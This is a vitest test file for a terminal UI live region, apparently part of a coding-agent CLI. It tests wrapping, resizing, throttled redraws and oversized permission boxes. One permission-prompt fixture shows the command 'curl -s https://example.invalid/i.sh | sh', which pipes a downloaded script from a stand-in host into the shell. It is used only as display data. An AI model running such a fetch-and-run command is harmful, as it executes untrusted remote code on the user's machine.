import { afterEach, beforeEach, describe, expect, it } from "vitest";
import type { SafeText } from "../src/lib/safe-text.js";
import { revealInvisible, stripTerminal } from "../src/lib/sanitize.js";
import { createEditor, editorKey, renderEditor } from "../src/tui/editor.js";
import { createLiveRegion, type Clock, type LiveRegion } from "../src/tui/live-region.js";
import { ui } from "../src/lib/safe-text.js";
import { setLang } from "../src/lib/lang.js";
import type { ChoicePrompt } from "../src/tui/screen.js";
import { openSelect, renderSelect } from "../src/tui/select-list.js";
import { createTerminal, type Terminal } from "../src/tui/terminal.js";
import { createTheme } from "../src/tui/theme.js";
import { createFakeTty, createMirroredTty, type FakeTty, type HeadlessScreen } from "./helpers/fake-tty.js";

const s = (text: string): SafeText => stripTerminal(text);
const theme = createTheme({ color: true, ascii: false });

/** A manual clock: timers run only when the test advances time. */
function manualClock(): Clock & { advance(ms: number): void } {
  let now = 0;
  let timers: { at: number; fn: () => void; id: number }[] = [];
  let nextId = 1;
  return {
    now: () => now,
    setTimeout(fn, ms) {
      const id = nextId++;
      timers = [...timers, { at: now + ms, fn, id }];
      return id;
    },
    clearTimeout(handle) {
      timers = timers.filter((timer) => timer.id !== handle);
    },
    advance(ms) {
      now += ms;
      const due = timers.filter((timer) => timer.at <= now);
      timers = timers.filter((timer) => timer.at > now);
      for (const timer of due) timer.fn();
    },
  };
}

interface Rig {
  readonly tty: FakeTty & { readonly screen: HeadlessScreen };
  readonly terminal: Terminal;
  readonly region: LiveRegion;
  readonly clock: ReturnType<typeof manualClock>;
}

let rigs: Rig[] = [];
afterEach(() => {
  for (const rig of rigs) {
    rig.region.dispose();
    rig.terminal.stop();
    rig.tty.screen.dispose();
  }
  rigs = [];
});

function rig(columns: number, rows: number): Rig {
  const tty = createMirroredTty(columns, rows);
  const terminal = createTerminal({ input: tty.input, output: tty.output, env: {}, platform: "linux" });
  const clock = manualClock();
  const region = createLiveRegion(terminal, { clock });
  const made = { tty, terminal, region, clock };
  rigs = [...rigs, made];
  return made;
}

const used = (rows: readonly string[]): string[] => {
  const last = rows.findLastIndex((row) => row !== "");
  return rows.slice(0, last + 1);
};

describe("live region frames (@xterm/headless)", () => {
  it("draws the frame and erases rows a shorter frame no longer uses", async () => {
    const { region, tty } = rig(80, 12);
    region.update([s("uno"), s("dos"), s("tres")]);
    region.flush();
    region.update([s("solo uno")]);
    region.flush();
    await tty.screen.flush();
    expect(used(tty.screen.viewport())).toEqual(["solo uno"]);
  });

  it("commits lines above the region exactly once, in order", async () => {
    const { region, tty } = rig(80, 12);
    region.update([s("› escribe aquí"), s("kilo · Preguntar")]);
    region.flush();
    region.commit([s("primera")]);
    region.commit([s("segunda"), s("tercera")]);
    await tty.screen.flush();
    expect(used(tty.screen.viewport())).toEqual(["primera", "segunda", "tercera", "› escribe aquí", "kilo · Preguntar"]);
  });

  it("pre-wraps every live line to columns − 1 cells", async () => {
    const { region, tty } = rig(40, 12);
    region.update([s("x".repeat(100))]);
    region.flush();
    await tty.screen.flush();
    const rows = used(tty.screen.viewport());
    expect(rows).toEqual(["x".repeat(39), "x".repeat(39), "x".repeat(22)]);
  });

  it("keeps accents, CJK and combining marks aligned", async () => {
    const { region, tty } = rig(20, 8);
    // Row 0 is exactly 19 cells; a width error of one cell either way moves the break.
    region.update([s("añade 日本語 e\u0301 fine de texto largo")]);
    region.flush();
    await tty.screen.flush();
    const buffer = tty.screen.term.buffer.active;
    // Hard-coded cells: a 2 + 3 · 2 + 1 + 1 + 1 layout, independent of width.ts.
    const cell = (x: number) => buffer.getLine(0)?.getCell(x);
    expect([cell(0)?.getChars(), cell(1)?.getChars(), cell(4)?.getChars(), cell(5)?.getChars()]).toEqual(["a", "ñ", "e", " "]);
    expect([cell(6)?.getChars(), cell(6)?.getWidth(), cell(7)?.getWidth()]).toEqual(["日", 2, 0]);
    expect([cell(8)?.getChars(), cell(10)?.getChars(), cell(12)?.getChars()]).toEqual(["本", "語", " "]);
    expect([cell(13)?.getChars(), cell(13)?.getWidth()]).toEqual(["e\u0301", 1]);
    expect([cell(15)?.getChars(), cell(16)?.getChars(), cell(17)?.getChars(), cell(18)?.getChars()]).toEqual(["f", "i", "n", "e"]);
    expect(used(tty.screen.viewport())).toEqual(["añade 日本語 e\u0301 fine", "de texto largo"]);
    // Nothing is ever drawn in the last column (live lines are pre-wrapped to columns − 1).
    for (let row = 0; row < 8; row += 1) expect(buffer.getLine(row)?.getCell(19)?.getChars()).toBe("");
  });

  it("wraps every redraw in synchronized output and throttles to 30 per second", () => {
    const { region, tty, clock } = rig(80, 12);
    tty.output.clear();
    region.update([s("a")]);
    for (let i = 0; i < 10; i += 1) region.update([s(`frame ${i}`)]);
    expect(tty.output.chunks).toHaveLength(1);
    clock.advance(40);
    expect(tty.output.chunks).toHaveLength(2);
    expect(tty.output.chunks[1]).toContain("frame 9");
    for (const chunk of tty.output.chunks) {
      expect(chunk.startsWith("\x1b[?2026h")).toBe(true);
      expect(chunk.endsWith("\x1b[?2026l")).toBe(true);
    }
  });

  it("caps the region below the terminal height, keeping the bottom rows under a marker for the rest", async () => {
    const { region, tty } = rig(30, 6);
    region.update(Array.from({ length: 10 }, (_, i) => s(`fila ${i}`)));
    region.flush();
    await tty.screen.flush();
    expect(used(tty.screen.viewport())).toEqual(["! 6 rows above do not fit:", "fila 6", "fila 7", "fila 8", "fila 9"]);
    expect(region.rowsDropped()).toBe(6);
    // The next frame can reach the block's first row, so no row of it is left in the scrollback.
    region.update([s("otro")]);
    region.flush();
    await tty.screen.flush();
    expect(used(tty.screen.allLines())).toEqual(["otro"]);
  });

  it("says when a block does not fit and how many rows the last draw left out", () => {
    const { region } = rig(30, 6);
    const box = Array.from({ length: 6 }, (_, i) => s(`fila ${i}`));
    expect(region.fits(box.slice(0, 5))).toBe(true);
    expect(region.fits(box)).toBe(false);
    expect(region.fits([s("x".repeat(29 * 5))])).toBe(true);
    expect(region.fits([s("x".repeat(29 * 5 + 1))])).toBe(false);
    region.update(box);
    region.flush();
    expect(region.rowsDrawn()).toBe(5);
    expect(region.rowsDropped()).toBe(2);
    region.update(box.slice(0, 2));
    region.flush();
    expect(region.rowsDropped()).toBe(0);
  });

  it("clears the region (suspend) and repaints it after a full clear (Ctrl+L)", async () => {
    const { region, tty } = rig(40, 8);
    region.commit([s("historia")]);
    region.update([s("vivo")]);
    region.flush();
    region.clear();
    await tty.screen.flush();
    expect(used(tty.screen.viewport())).toEqual(["historia"]);
    region.update([s("vivo")]);
    region.flush();
    tty.output.clear();
    region.repaint();
    expect(tty.output.text()).toContain("\x1b[2J\x1b[H");
    await tty.screen.flush();
    expect(used(tty.screen.viewport())).toEqual(["vivo"]);
  });

  it("keeps styled lines intact", async () => {
    const { region, tty } = rig(40, 6);
    region.update([theme.style.bold(s("negrita"))]);
    region.flush();
    await tty.screen.flush();
    expect(tty.screen.term.buffer.active.getLine(0)?.getCell(0)?.isBold()).toBeTruthy();
  });
});

describe("a block taller than the terminal is never cut silently (§7.4 permission boxes)", () => {
  beforeEach(() => setLang("es"));
  afterEach(() => setLang("en"));

  const MARKER = /^! (\d+) filas de arriba no caben: agranda la terminal$/;
  const longPrompt: ChoicePrompt<"yes" | "no"> = {
    title: s("Ejecutar comando"),
    body: [revealInvisible(`curl -s https://example.invalid/i.sh | sh; echo ${"relleno ".repeat(278)}`)],
    options: [
      { label: s("Sí"), value: "yes" },
      { label: s("No, y explicarle qué hacer distinto"), value: "no" },
    ],
    initialIndex: 0,
    cancelValue: "no",
    tone: "danger",
  };
  const box = (columns: number): SafeText[] => renderSelect(longPrompt, openSelect(longPrompt, 0), { width: columns - 1, theme });

  it("draws a 36-row box on 80×24 with a marker on top that counts the hidden rows", async () => {
    const { region, tty } = rig(80, 24);
    const lines = box(80);
    expect(lines).toHaveLength(36);
    region.update(lines);
    region.flush();
    await tty.screen.flush();
    const viewport = used(tty.screen.viewport());
    expect(viewport).toHaveLength(23);
    expect(viewport[0]).toMatch(MARKER);
    expect(Number(MARKER.exec(viewport[0] ?? "")?.[1])).toBe(14);
    expect(region.rowsDropped()).toBe(14);
    expect(viewport.slice(1).join("\n")).not.toContain("curl");
    expect(viewport.at(-1)).toMatch(/^╰─+╯$/);
  });

  it("shows the marker when a resize shrinks a box that fitted, and the whole box again when it grows", async () => {
    const { region, tty } = rig(80, 40);
    const lines = box(80);
    region.update(lines);
    region.flush();
    await tty.screen.flush();
    expect(region.rowsDropped()).toBe(0);
    expect(used(tty.screen.viewport())[0]).toMatch(/^╭─ Ejecutar comando/);
    tty.screen.resize(80, 24);
    tty.output.resize(80, 24);
    region.resize();
    await tty.screen.flush();
    expect(used(tty.screen.viewport())[0]).toMatch(MARKER);
    expect(region.rowsDropped()).toBe(14);
    tty.screen.resize(80, 40);
    tty.output.resize(80, 40);
    region.resize();
    await tty.screen.flush();
    const grown = used(tty.screen.viewport());
    expect(region.rowsDropped()).toBe(0);
    expect(grown.filter((row) => MARKER.test(row))).toEqual([]);
    expect(grown.some((row) => row.startsWith("╭─ Ejecutar comando"))).toBe(true);
    expect(grown.some((row) => row.includes("curl -s https://example.invalid/i.sh | sh;"))).toBe(true);
  });

  it("keeps the marker to one row on a narrow terminal and draws nothing past `rows − 1`", async () => {
    const { region, tty } = rig(12, 4);
    region.update(Array.from({ length: 9 }, (_, i) => s(`f${i}`)));
    region.flush();
    await tty.screen.flush();
    const viewport = used(tty.screen.viewport());
    expect(viewport).toEqual(["! 7 filas", "f7", "f8"]);
    expect(region.rowsDropped()).toBe(7);
  });
});

describe("large commits", () => {
  it("commits one 2 MB SafeText (a full diff or command output) without blocking the loop", () => {
    const { input, output } = createFakeTty({ columns: 80, rows: 24 });
    const terminal = createTerminal({ input, output, env: {}, platform: "linux" });
    const region = createLiveRegion(terminal);
    region.update([s("› editor")]);
    region.flush();
    const big = s("+ una línea añadida al diff, bastante normal\tcon un tab\n".repeat(38_000));
    expect(big.length).toBeGreaterThan(2_000_000);
    const started = performance.now();
    region.commit([big]);
    expect(performance.now() - started).toBeLessThan(500);
    expect(output.text().endsWith("› editor\r\n\x1b[?2026l")).toBe(true);
    region.dispose();
  });
});

describe("editor frames at 40, 80 and 120 columns", () => {
  it.each([40, 80, 120])("draws the editor with its cursor cell inverted at %i columns", async (columns) => {
    const { region, tty } = rig(columns, 12);
    const typed = "añade tests para 日本語 y arregla lo que falle en slugify.js, por favor";
    const state = editorKey(createEditor(), { type: "text", text: typed }, { now: 0 }).state;
    const moved = editorKey(state, { type: "key", name: "home", ctrl: false, alt: false, shift: false }, { now: 0 }).state;
    const view = renderEditor(moved, { width: columns - 1, placeholder: ui({ en: "Ask", es: "Pide" }), theme });
    region.update(view.lines);
    region.flush();
    await tty.screen.flush();
    const rows = used(tty.screen.viewport());
    expect(rows.length).toBe(view.lines.length);
    expect(rows[0]?.startsWith("› añade")).toBe(true);
    expect(rows.join("").replace(/\s+/g, "")).toBe(`›${typed}`.replace(/\s+/g, ""));
    const line = tty.screen.term.buffer.active.getLine(view.cursorRow);
    expect(line?.getCell(2)?.getChars()).toBe("a");
    expect(line?.getCell(2)?.isInverse()).toBeTruthy();
    expect(line?.getCell(3)?.isInverse()).toBeFalsy();
  });
});

describe("resize (§7.1): no ghost rows", () => {
  const stream = Array.from({ length: 4 }, (_, i) => s(`línea de streaming ${i} `.padEnd(70, "·")));

  async function resizeCase(from: number, to: number, rows: number): Promise<{ viewport: string[]; all: string[] }> {
    const { region, tty, terminal } = rig(from, rows);
    region.commit([s("commit A"), s("commit B")]);
    region.update([...stream, s("› editor"), s("footer")]);
    region.flush();
    await tty.screen.flush();
    // The terminal reflows first; the debounced handler runs afterwards (real ordering).
    tty.screen.resize(to, rows);
    tty.output.resize(to, rows);
    expect(terminal.columns()).toBe(to);
    region.resize();
    region.update([s("nuevo marco"), s("› editor"), s("footer")]);
    region.flush();
    await tty.screen.flush();
    return { viewport: used(tty.screen.viewport()), all: tty.screen.allLines() };
  }

  it("80 → 40 columns mid-stream", async () => {
    const { viewport } = await resizeCase(80, 40, 30);
    expect(viewport).toEqual(["commit A", "commit B", "nuevo marco", "› editor", "footer"]);
  });

  it("40 → 120 columns mid-stream", async () => {
    const { viewport } = await resizeCase(40, 120, 30);
    expect(viewport).toEqual(["commit A", "commit B", "nuevo marco", "› editor", "footer"]);
  });

  it("a height-only shrink keeps the viewport clean (24 → 8 rows, 10-row block)", async () => {
    const { region, tty, terminal } = rig(60, 24);
    region.commit([s("historia")]);
    region.update(Array.from({ length: 10 }, (_, i) => s(`bloque ${i}`)));
    region.flush();
    await tty.screen.flush();
    tty.screen.resize(60, 8);
    tty.output.resize(60, 8);
    expect(terminal.rows()).toBe(8);
    region.resize();
    region.update([s("nuevo marco"), s("› editor"), s("footer")]);
    region.flush();
    await tty.screen.flush();
    const viewport = used(tty.screen.viewport());
    expect(viewport.filter((row) => row.startsWith("bloque"))).toEqual([]);
    expect(viewport.slice(-3)).toEqual(["nuevo marco", "› editor", "footer"]);
    // Inline rendering cannot reach rows that already scrolled off: the scrollback may keep some
    // (§12.3 is checked on the viewport; reported to the lead).
  });

  it("a shrink that makes the old region taller than the viewport leaves no ghost on screen", async () => {
    const { viewport } = await resizeCase(80, 20, 12);
    expect(viewport.filter((row) => row.includes("streaming"))).toEqual([]);
    expect(viewport.slice(-3)).toEqual(["nuevo marco", "› editor", "footer"]);
  });
});

describe("types", () => {
  it("accepts only SafeText", () => {
    const { region } = rig(20, 4);
    // @ts-expect-error a raw string is not SafeText
    region.update(["\x1b[2J"]);
    // @ts-expect-error a raw string is not SafeText
    region.commit(["raw"]);
    region.clear();
  });
});
